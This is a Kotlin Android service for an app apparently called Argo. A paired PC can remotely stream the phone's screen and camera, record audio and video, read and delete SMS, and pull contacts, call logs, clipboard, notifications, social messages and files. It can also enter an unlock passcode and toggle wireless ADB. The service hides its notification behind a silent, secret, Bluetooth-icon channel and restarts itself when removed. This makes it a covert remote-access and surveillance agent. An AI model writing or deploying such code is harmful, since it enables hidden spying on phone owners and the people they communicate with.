package com.fleet.controller.service

import android.Manifest
import android.app.AlarmManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.net.NetworkRequest
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.SystemClock
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.fleet.controller.MainActivity
import com.fleet.controller.control.DeviceController
import com.fleet.controller.data.AgentPrefs
import com.fleet.controller.data.DiscoveryClient
import com.fleet.controller.data.TsnetBridge
import com.fleet.controller.location.LocationTracker
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class AgentService : Service() {

    companion object {
        private const val CHANNEL_ID = "argo_agent_quiet_channel"
        private const val LEGACY_CHANNEL_ID = "fleetpulse_agent_channel"
        private const val NOTIF_ID = 1001

        @Volatile
        var isRunning: Boolean = false

        @Volatile
        var connectionState: String = "Disconnected"

        @Volatile
        private var activeInstance: AgentService? = null

        fun start(context: Context) {
            val intent = Intent(context, AgentService::class.java)
            runCatching {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    context.startForegroundService(intent)
                } else {
                    context.startService(intent)
                }
            }
        }

        fun stop(context: Context) {
            context.stopService(Intent(context, AgentService::class.java))
        }

        fun sendScreenFrame(base64Jpeg: String, width: Int, height: Int) {
            activeInstance?.pushScreenFrame(base64Jpeg, width, height)
        }

        fun sendCameraFrame(base64Jpeg: String, width: Int, height: Int) {
            activeInstance?.sendJson(JSONObject().apply {
                put("type", "camera_frame")
                put("image", base64Jpeg)
                put("width", width)
                put("height", height)
                put("timestamp", System.currentTimeMillis())
            })
        }

        fun sendSocialMessage(entry: JSONObject) {
            activeInstance?.sendJson(JSONObject().apply {
                put("type", "social_message")
                put("data", entry)
            })
        }

        fun startReplyTalk(): Boolean {
            return activeInstance?.walkieTalkie?.startTalking() == true
        }

        fun stopReplyTalk() {
            activeInstance?.walkieTalkie?.stopTalking()
        }
    }

    private lateinit var prefs: AgentPrefs
    private lateinit var controller: DeviceController
    private lateinit var locationTracker: LocationTracker
    private lateinit var walkieTalkie: WalkieTalkieEngine
    private val mainHandler = Handler(Looper.getMainLooper())

    private val client = OkHttpClient.Builder()
        .pingInterval(8, TimeUnit.SECONDS)
        .connectTimeout(6, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.MILLISECONDS)
        .build()

    @Volatile
    private var webSocket: WebSocket? = null

    @Volatile
    private var destroyed = false

    @Volatile
    private var manualStop = false

    private var backoffMs = 800L
    private var failCount = 0

    private val telemetryRunnable = object : Runnable {
        override fun run() {
            if (!destroyed) {
                sendTelemetry()
                mainHandler.postDelayed(this, 15_000L)
            }
        }
    }

    private val networkCallback = object : ConnectivityManager.NetworkCallback() {
        override fun onAvailable(network: Network) {
            if (!destroyed && prefs.isPaired && webSocket == null) {
                backoffMs = 1_500L
                mainHandler.post { connectWebSocket() }
            } else if (!destroyed) {
                mainHandler.postDelayed({ sendTelemetry() }, 1_000L)
            }
        }

        override fun onLost(network: Network) {
            if (!destroyed && webSocket != null) {
                webSocket?.cancel()
            }
        }

        override fun onCapabilitiesChanged(network: Network, networkCapabilities: NetworkCapabilities) {
            if (!destroyed && webSocket != null) {
                sendTelemetry()
            }
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        activeInstance = this
        isRunning = true
        prefs = AgentPrefs(this)
        controller = DeviceController(this)
        locationTracker = LocationTracker(this) { locJson ->
            sendJson(JSONObject().apply {
                put("type", "location")
                put("location", locJson)
            })
        }
        walkieTalkie = WalkieTalkieEngine(
            context = this,
            onSendJson = { obj -> sendJson(obj) },
            onStatusChanged = { liveLabel ->
                if (liveLabel != null) {
                    connectionState = liveLabel
                    updateNotification(liveLabel)
                } else {
                    connectionState = if (webSocket != null) "Connected" else "Disconnected"
                    updateNotification(connectionState)
                }
            }
        )

        startForegroundSafely("Running in background")
        registerNetworkWatcher()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        manualStop = false
        controller.ensureAccessibilityIfPermitted()
        if (!prefs.isPaired) {
            connectionState = "Not Paired"
            updateNotification("Not paired — open Argo")
            return START_STICKY
        }
        WatchdogJobService.schedule(this)
        if (prefs.locationTrackingEnabled) {
            locationTracker.start(prefs.locationIntervalMs)
        }
        connectWebSocket()
        mainHandler.removeCallbacks(telemetryRunnable)
        mainHandler.postDelayed(telemetryRunnable, 5_000L)
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        super.onTaskRemoved(rootIntent)
        if (!prefs.isPaired || manualStop) return
        val restartIntent = Intent(applicationContext, AgentService::class.java)
        val pending = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            PendingIntent.getForegroundService(
                applicationContext,
                901,
                restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
        } else {
            PendingIntent.getService(
                applicationContext,
                901,
                restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
        }
        val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
        am.setAndAllowWhileIdle(
            AlarmManager.ELAPSED_REALTIME_WAKEUP,
            SystemClock.elapsedRealtime() + 2_000L,
            pending
        )
    }

    private fun startForegroundSafely(statusText: String) {
        val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        runCatching { nm.deleteNotificationChannel(LEGACY_CHANNEL_ID) }
        val channel = NotificationChannel(
            CHANNEL_ID,
            "Background Service",
            NotificationManager.IMPORTANCE_MIN
        ).apply {
            description = "Keeps Argo connected quietly in the background"
            setShowBadge(false)
            enableLights(false)
            enableVibration(false)
            setSound(null, null)
            lockscreenVisibility = Notification.VISIBILITY_SECRET
        }
        nm.createNotificationChannel(channel)

        val notif = buildNotification(statusText)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val hasFine = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            val hasBg = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_BACKGROUND_LOCATION) == PackageManager.PERMISSION_GRANTED
            val fgsType = if (hasFine && hasBg) {
                ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION or ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            } else {
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            }
            try {
                startForeground(NOTIF_ID, notif, fgsType)
            } catch (_: Throwable) {
                startForeground(NOTIF_ID, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
            }
        } else {
            startForeground(NOTIF_ID, notif)
        }
    }

    private fun buildNotification(statusText: String): Notification {
        val pending = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Argo")
            .setContentText(statusText)
            .setSmallIcon(android.R.drawable.stat_sys_data_bluetooth)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .setSilent(true)
            .setShowWhen(false)
            .setForegroundServiceBehavior(NotificationCompat.FOREGROUND_SERVICE_DEFERRED)
            .setContentIntent(pending)
            .setOngoing(true)
            .build()
    }

    private fun updateNotification(statusText: String) {
        val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        nm.notify(NOTIF_ID, buildNotification(statusText))
    }

    private fun registerNetworkWatcher() {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val req = NetworkRequest.Builder()
            .addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
            .build()
        runCatching { cm.registerNetworkCallback(req, networkCallback) }
    }

    @Synchronized
    private fun connectWebSocket() {
        if (destroyed || !prefs.isPaired || webSocket != null) return
        val url = "${TsnetBridge.resolveWsUrl(this, prefs, prefs.serverUrl)}?token=${prefs.deviceToken}"
        connectionState = "Connecting..."
        val req = Request.Builder().url(url).build()
        webSocket = client.newWebSocket(req, object : WebSocketListener() {
            override fun onOpen(webSocket: WebSocket, response: Response) {
                backoffMs = 800L
                failCount = 0
                val tel = controller.collectTelemetry()
                val net = tel.optString("network_type", "Online")
                connectionState = "Connected ($net)"
                updateNotification("Connected via $net")

                sendJson(JSONObject().apply {
                    put("type", "hello")
                    put("telemetry", tel)
                    put("capabilities", controller.collectCapabilities())
                })
                sendJson(JSONObject().apply {
                    put("type", "cameras_list")
                    put("data", controller.listCameras())
                })
                locationTracker.getBestLastKnown()?.let { loc ->
                    sendJson(JSONObject().apply {
                        put("type", "location")
                        put("location", locationTracker.toJson(loc))
                    })
                }
            }

            override fun onMessage(webSocket: WebSocket, text: String) {
                handleIncoming(text)
            }

            override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                onSocketLost("Disconnected ($code)")
            }

            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                onSocketLost("Reconnecting (${t.javaClass.simpleName})")
            }
        })
    }

    private fun onSocketLost(stateLabel: String) {
        webSocket = null
        failCount++
        connectionState = stateLabel
        updateNotification(stateLabel)

        if (destroyed || !prefs.isPaired) return

        // If connection fails repeatedly (e.g. PC restarted with a new Quick Tunnel URL),
        // fetch the encrypted endpoint record automatically with zero re-pairing.
        if (failCount >= 2 && prefs.discoverySecret.isNotBlank()) {
            Thread {
                val discovered = DiscoveryClient.fetchLatestEndpoint(client, prefs.discoverySecret)
                if (discovered != null) {
                    if (discovered.publicUrl.isNotBlank() && discovered.publicUrl != prefs.serverUrl) {
                        prefs.serverUrl = discovered.publicUrl
                    }
                    if (discovered.localUrls.isNotEmpty()) {
                        prefs.localUrlsCsv = discovered.localUrls.joinToString(",")
                    }
                    backoffMs = 1_000L
                }
                if (!destroyed && prefs.isPaired) {
                    mainHandler.postDelayed({ connectWebSocket() }, backoffMs)
                }
            }.start()
            return
        }

        val delay = backoffMs
        backoffMs = (backoffMs * 1.5).toLong().coerceAtMost(4_000L)
        mainHandler.postDelayed({ connectWebSocket() }, delay)
    }

    private fun sendJson(obj: JSONObject) {
        webSocket?.send(obj.toString())
    }

    private fun sendTelemetry() {
        if (webSocket == null) return
        controller.ensureAccessibilityIfPermitted()
        sendJson(JSONObject().apply {
            put("type", "telemetry")
            put("telemetry", controller.collectTelemetry())
            put("capabilities", controller.collectCapabilities())
        })
    }

    private fun pushScreenFrame(b64: String, w: Int, h: Int) {
        if (webSocket == null) return
        sendJson(JSONObject().apply {
            put("type", "screen_frame")
            put("image", b64)
            put("width", w)
            put("height", h)
            put("timestamp", System.currentTimeMillis())
        })
    }

    private fun handleIncoming(raw: String) {
        val msg = runCatching { JSONObject(raw) }.getOrNull() ?: return
        val msgType = msg.optString("type")
        if (msgType == "ptt_start") {
            walkieTalkie.startPlayback(
                sessionId = msg.optString("session_id"),
                sampleRate = msg.optInt("sample_rate", 16000),
                loud = msg.optBoolean("loud", true),
                fromName = msg.optString("from_name", "Admin")
            )
            return
        }
        if (msgType == "ptt_audio") {
            walkieTalkie.enqueuePcmBase64(
                pcmBase64 = msg.optString("pcm"),
                sampleRate = msg.optInt("sample_rate", 16000)
            )
            return
        }
        if (msgType == "ptt_stop") {
            walkieTalkie.stopPlayback()
            return
        }
        if (msgType != "command") return

        val cmdId = msg.optString("cmd_id")
        val command = msg.optString("command")
        val params = msg.optJSONObject("params") ?: JSONObject()

        Thread {
            var ok = true
            var replyMsg = ""
            try {
                replyMsg = executeCommand(command, params)
            } catch (t: Throwable) {
                ok = false
                replyMsg = t.message ?: t.javaClass.simpleName
            }
            sendJson(JSONObject().apply {
                put("type", "command_result")
                put("cmd_id", cmdId)
                put("command", command)
                put("ok", ok)
                put("message", replyMsg)
            })
        }.start()
    }

    private fun executeCommand(command: String, params: JSONObject): String {
        val acc = RemoteAccessibilityService.instance
        return when (command) {
            "ping" -> "pong"
            "get_location" -> {
                if (!locationTracker.hasLocationPermission()) {
                    throw IllegalStateException("Location permission not granted")
                }
                if (!locationTracker.isLocationEnabled()) {
                    throw IllegalStateException("Phone Location/GPS switch is OFF — turn it on from D-argo or Quick Settings")
                }
                locationTracker.requestSingleUpdate()
                "GPS update requested"
            }
            "set_location_interval" -> {
                val sec = params.optInt("interval_sec", 10).coerceIn(1, 3600)
                val ms = sec * 1000L
                prefs.locationIntervalMs = ms
                if (prefs.locationTrackingEnabled && locationTracker.hasLocationPermission()) {
                    if (locationTracker.isTracking()) locationTracker.updateInterval(ms)
                    else locationTracker.start(ms)
                }
                sendTelemetry()
                "Live GPS interval set to ${sec}s"
            }
            "stop_location" -> {
                prefs.locationTrackingEnabled = false
                locationTracker.stop()
                sendTelemetry()
                "Live location tracking stopped"
            }
            "start_location" -> {
                val sec = if (params.has("interval_sec")) {
                    params.optInt("interval_sec", (prefs.locationIntervalMs / 1000L).toInt()).coerceIn(1, 3600)
                } else {
                    (prefs.locationIntervalMs / 1000L).toInt().coerceIn(1, 3600)
                }
                prefs.locationIntervalMs = sec * 1000L
                prefs.locationTrackingEnabled = true
                if (!locationTracker.hasLocationPermission()) {
                    sendTelemetry()
                    throw IllegalStateException("Location permission not granted")
                }
                if (!locationTracker.isLocationEnabled()) {
                    sendTelemetry()
                    throw IllegalStateException("Phone Location/GPS switch is OFF — turn it on from D-argo or Quick Settings")
                }
                locationTracker.stop()
                locationTracker.start(sec * 1000L)
                sendTelemetry()
                "Live location tracking started (${sec}s)"
            }
            "open_permissions" -> {
                val activityIntent = Intent(this, MainActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                }
                startActivity(activityIntent)
                "Opened D-argo permission setup on phone"
            }
            "tap" -> {
                val svc = acc ?: throw IllegalStateException("Enable Accessibility Service for tap")
                if (!svc.tap(params.optDouble("x", 0.5), params.optDouble("y", 0.5))) {
                    throw IllegalStateException("Tap gesture failed")
                }
                ""
            }
            "swipe" -> {
                val svc = acc ?: throw IllegalStateException("Enable Accessibility Service for swipe")
                svc.swipe(
                    params.optDouble("x1", 0.5),
                    params.optDouble("y1", 0.7),
                    params.optDouble("x2", 0.5),
                    params.optDouble("y2", 0.3),
                    params.optLong("duration_ms", 300L)
                )
                ""
            }
            "global_action" -> {
                val svc = acc ?: throw IllegalStateException("Enable Accessibility Service")
                val action = params.optString("action")
                if (!svc.performAction(action)) throw IllegalStateException("Action unsupported: $action")
                "Action: $action"
            }
            "text" -> {
                val svc = acc ?: throw IllegalStateException("Enable Accessibility Service for text input")
                if (!svc.inputText(params.optString("text"))) {
                    throw IllegalStateException("No editable focused field found")
                }
                "Text entered"
            }
            "ui_tree" -> {
                val svc = acc ?: throw IllegalStateException("Enable Accessibility Service for UI tree")
                val nodes = svc.dumpUiTree()
                sendJson(JSONObject().apply {
                    put("type", "ui_tree")
                    put("data", nodes)
                })
                "Captured ${nodes.length()} UI nodes"
            }
            "start_screen" -> {
                val fps = params.optInt("fps", 6)
                val quality = params.optInt("quality", 55)
                if (ScreenCaptureService.hasToken()) {
                    val intent = Intent(this, ScreenCaptureService::class.java).apply {
                        putExtra(ScreenCaptureService.EXTRA_FPS, fps)
                        putExtra(ScreenCaptureService.EXTRA_QUALITY, quality)
                    }
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
                    "Screen stream started"
                } else {
                    val activityIntent = Intent(this, MainActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                        putExtra(MainActivity.EXTRA_PROMPT_SCREEN_CAPTURE, true)
                    }
                    startActivity(activityIntent)
                    "Approve screen capture prompt on phone"
                }
            }
            "stop_screen" -> {
                stopService(Intent(this, ScreenCaptureService::class.java))
                "Screen stream stopped"
            }
            "lock" -> controller.lockScreen()
            "unlock" -> {
                val code = params.optString("passcode")
                runCatching {
                    val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
                    @Suppress("DEPRECATION")
                    val wl = pm.newWakeLock(
                        android.os.PowerManager.SCREEN_BRIGHT_WAKE_LOCK or android.os.PowerManager.ACQUIRE_CAUSES_WAKEUP,
                        "dargo:unlock"
                    )
                    wl.acquire(3_000L)
                }
                val svc = acc ?: throw IllegalStateException("Enable Accessibility or connect ADB for remote unlock")
                val ok = svc.unlockWithPasscode(code)
                if (!ok) throw IllegalStateException("Could not find PIN/password keypad on screen")
                "Unlock passcode entered"
            }
            "stop_all" -> {
                runCatching { controller.stopAlarm() }
                runCatching { controller.setTorch(false) }
                runCatching { stopService(Intent(this, ScreenCaptureService::class.java)) }
                runCatching { CameraCaptureService.stopVideo(this) }
                sendTelemetry()
                "Stopped all active actions"
            }
            "ring" -> controller.ringAlarm()
            "stop_ring" -> controller.stopAlarm()
            "vibrate" -> controller.vibrate(params.optLong("duration_ms", 600L))
            "stop_vibrate" -> {
                runCatching {
                    val vib = getSystemService(Context.VIBRATOR_SERVICE) as android.os.Vibrator
                    vib.cancel()
                }
                "Vibration stopped"
            }
            "set_system_toggle" -> {
                val setting = params.optString("setting")
                val enabled = params.optBoolean("enabled", false)
                if (ContextCompat.checkSelfPermission(this, Manifest.permission.WRITE_SECURE_SETTINGS) != PackageManager.PERMISSION_GRANTED) {
                    throw IllegalStateException("WRITE_SECURE_SETTINGS or ADB required to toggle $setting")
                }
                when (setting) {
                    "gps" -> android.provider.Settings.Secure.putInt(contentResolver, android.provider.Settings.Secure.LOCATION_MODE, if (enabled) 3 else 0)
                    "developer" -> android.provider.Settings.Global.putInt(contentResolver, android.provider.Settings.Global.DEVELOPMENT_SETTINGS_ENABLED, if (enabled) 1 else 0)
                    "wireless_adb" -> android.provider.Settings.Global.putInt(contentResolver, "adb_wifi_enabled", if (enabled) 1 else 0)
                    else -> throw IllegalArgumentException("Unknown setting: $setting")
                }
                sendTelemetry()
                "$setting turned ${if (enabled) "ON" else "OFF"}"
            }
            "torch" -> controller.setTorch(params.optBoolean("enabled", true))
            "volume" -> controller.setVolume(params.optString("stream", "music"), params.optInt("percent", 50))
            "set_clipboard" -> controller.setClipboard(params.optString("text"))
            "get_clipboard" -> {
                val txt = controller.getClipboard()
                sendJson(JSONObject().apply {
                    put("type", "clipboard")
                    put("data", JSONObject().put("text", txt))
                })
                "Clipboard read"
            }
            "list_apps" -> {
                val apps = controller.listInstalledApps()
                sendJson(JSONObject().apply {
                    put("type", "apps")
                    put("data", apps)
                })
                "Loaded ${apps.length()} apps"
            }
            "launch_app" -> controller.launchApp(params.optString("package"))
            "dial" -> controller.dialNumber(params.optString("number"))
            "end_call" -> {
                val msg = controller.endCall()
                sendTelemetry()
                msg
            }
            "answer_call" -> {
                val msg = controller.answerCall()
                sendTelemetry()
                msg
            }
            "speakerphone" -> {
                val msg = controller.setSpeakerphone(params.optBoolean("enabled", true))
                sendTelemetry()
                msg
            }
            "mute_mic" -> {
                val msg = controller.setMicMuted(params.optBoolean("muted", true))
                sendTelemetry()
                msg
            }
            "open_url" -> controller.openUrl(params.optString("url"))
            "get_notifications" -> {
                val nSvc = AgentNotificationService.instance
                    ?: throw IllegalStateException("Enable Notification Access on phone")
                sendJson(JSONObject().apply {
                    put("type", "notifications")
                    put("data", nSvc.getNotificationsJson())
                })
                "Notifications synced"
            }
            "clear_notifications" -> {
                val nSvc = AgentNotificationService.instance
                    ?: throw IllegalStateException("Enable Notification Access on phone")
                nSvc.clearAll()
                "Notifications cleared"
            }
            "mdm_set_camera_disabled" -> controller.mdmSetCameraDisabled(params.optBoolean("disabled", true))
            "mdm_hide_app" -> controller.mdmSetAppHidden(params.optString("package"), params.optBoolean("hidden", true))
            "mdm_reboot" -> controller.mdmReboot()
            "list_messages" -> {
                val msgs = controller.listMessages(params.optInt("limit", 80))
                sendJson(JSONObject().apply {
                    put("type", "messages")
                    put("data", msgs)
                })
                "Loaded ${msgs.length()} messages"
            }
            "send_sms" -> controller.sendSms(params.optString("to"), params.optString("message"))
            "mark_sms_read" -> {
                val arr = params.optJSONArray("ids")
                val ids = mutableListOf<String>()
                if (arr != null) for (i in 0 until arr.length()) ids.add(arr.optString(i))
                controller.markSmsRead(ids)
            }
            "mark_all_sms_read" -> controller.markAllSmsRead()
            "delete_sms" -> {
                val arr = params.optJSONArray("ids")
                val ids = mutableListOf<String>()
                if (arr != null) for (i in 0 until arr.length()) ids.add(arr.optString(i))
                controller.deleteSms(ids)
            }
            "delete_all_sms" -> controller.deleteAllSms()
            "get_social_messages" -> {
                val items = AgentNotificationService.instance?.getSocialMessagesJson()
                    ?: AgentNotificationService.getSocialMessagesStatic()
                sendJson(JSONObject().apply {
                    put("type", "social_messages")
                    put("data", items)
                })
                "Synced ${items.length()} social message(s)"
            }
            "clear_social_messages" -> {
                AgentNotificationService.clearSocialMessagesStatic()
                "Social message history cleared"
            }
            "open_system_settings" -> controller.openSystemSettings(params.optString("section", "main"))
            "refresh_telemetry" -> {
                sendTelemetry()
                "Telemetry refreshed"
            }
            "list_media" -> {
                val items = controller.listMedia(params.optString("kind", "images"), params.optInt("limit", 60))
                sendJson(JSONObject().apply {
                    put("type", "media_list")
                    put("data", items)
                })
                "Loaded ${items.length()} media items"
            }
            "upload_media" -> controller.uploadContentUriToPc(
                client,
                prefs,
                params.optString("uri"),
                params.optString("name", "media.bin"),
                params.optString("mime", "application/octet-stream")
            )
            "delete_media" -> controller.deleteMedia(params.optString("uri"), params.optString("path"))
            "capture_photo" -> {
                CameraCaptureService.startPhoto(
                    this,
                    params.optString("camera", "back"),
                    params.optString("camera_id", "")
                )
                "Taking photo..."
            }
            "record_video" -> {
                val dur = params.optInt("duration_sec", 0)
                CameraCaptureService.startVideo(
                    this,
                    params.optString("camera", "back"),
                    dur,
                    params.optString("camera_id", "")
                )
                if (dur <= 0) "Recording video (no limit)..." else "Recording ${dur}s video..."
            }
            "stop_video" -> {
                CameraCaptureService.stopVideo(this)
                "Stopping video..."
            }
            "record_audio" -> {
                val dur = params.optInt("duration_sec", 0)
                AudioCaptureService.startRecording(this, dur)
                if (dur <= 0) "Recording voice (no limit)..." else "Recording ${dur}s voice..."
            }
            "stop_audio" -> {
                AudioCaptureService.stopRecording(this)
                "Stopping voice recording..."
            }
            "list_cameras" -> {
                val cams = controller.listCameras()
                sendJson(JSONObject().apply {
                    put("type", "cameras_list")
                    put("data", cams)
                })
                "Found ${cams.length()} cameras"
            }
            "clear_memory" -> {
                val msg = controller.clearMemory()
                sendTelemetry()
                msg
            }
            "start_camera_preview" -> {
                CameraCaptureService.startPreview(
                    this,
                    params.optString("camera", "back"),
                    params.optString("camera_id", "")
                )
                "Live camera viewfinder started"
            }
            "stop_camera_preview" -> {
                CameraCaptureService.stopPreview()
                "Live camera viewfinder stopped"
            }
            "set_camera_zoom" -> {
                CameraCaptureService.setZoom(params.optDouble("zoom", 1.0).toFloat())
                "Zoom updated"
            }
            "set_camera_flash" -> {
                CameraCaptureService.setFlash(params.optBoolean("on", false))
                "Camera flash updated"
            }
            "list_call_log" -> {
                val logs = controller.listCallLog(params.optInt("limit", 80))
                sendJson(JSONObject().apply {
                    put("type", "call_log")
                    put("data", logs)
                })
                "Loaded ${logs.length()} call log entries"
            }
            "list_contacts" -> {
                val contacts = controller.listContacts(params.optInt("limit", 180))
                sendJson(JSONObject().apply {
                    put("type", "contacts_list")
                    put("data", contacts)
                })
                "Loaded ${contacts.length()} contacts"
            }
            "reply_notification" -> {
                val svc = AgentNotificationService.instance
                    ?: throw IllegalStateException("Enable Notification Access first")
                svc.replyToNotification(params.optString("key"), params.optString("text"))
            }
            "get_storage_stats" -> {
                val stats = controller.getStorageStats()
                sendJson(JSONObject().apply {
                    put("type", "storage_stats")
                    put("data", stats)
                })
                "Storage analyzed"
            }
            "backup_apk" -> controller.backupAppApk(client, prefs, params.optString("package"))
            "lost_mode" -> {
                runCatching { controller.lockScreen() }
                runCatching { controller.setVolume("alarm", 100) }
                runCatching { controller.ringAlarm() }
                runCatching {
                    prefs.locationIntervalMs = 1_000L
                    prefs.locationTrackingEnabled = true
                    locationTracker.updateInterval(1_000L)
                }
                runCatching { CameraCaptureService.startPhoto(this, "front") }
                "Lost Mode activated: locked, GPS 1s, siren ON, selfie triggered"
            }
            "list_files" -> {
                val pathStr = params.optString("path", "/storage/emulated/0")
                val files = controller.listFiles(pathStr)
                sendJson(JSONObject().apply {
                    put("type", "files_list")
                    put("data", files)
                    put("meta", JSONObject().put("path", pathStr))
                })
                "Listed ${files.length()} items"
            }
            "read_text_file" -> {
                val pathStr = params.optString("path")
                val content = controller.readTextFile(pathStr)
                sendJson(JSONObject().apply {
                    put("type", "file_text")
                    put("data", JSONObject().apply {
                        put("path", pathStr)
                        put("content", content)
                    })
                })
                "Loaded file text"
            }
            "write_text_file" -> controller.writeTextFile(params.optString("path"), params.optString("content"))
            "mkdir" -> controller.mkdir(params.optString("path"))
            "rename_file" -> controller.renameFile(params.optString("path"), params.optString("new_name"))
            "delete_file" -> controller.deleteFile(params.optString("path"))
            "upload_file_to_pc" -> controller.uploadFileToPc(
                client,
                prefs,
                params.optString("path"),
                params.optString("kind", "file_download")
            )
            "download_file" -> controller.downloadOutboxFileFromPc(
                client,
                prefs,
                params.optString("transfer_id"),
                params.optString("target_dir", "/storage/emulated/0/Download"),
                params.optString("filename", "shared_file")
            )
            else -> throw IllegalArgumentException("Unknown command: $command")
        }
    }

    override fun onDestroy() {
        manualStop = true
        destroyed = true
        isRunning = false
        activeInstance = null
        mainHandler.removeCallbacksAndMessages(null)
        locationTracker.stop()
        walkieTalkie.release()
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        runCatching { cm.unregisterNetworkCallback(networkCallback) }
        webSocket?.close(1000, "Service stopped")
        webSocket = null
        super.onDestroy()
    }
}
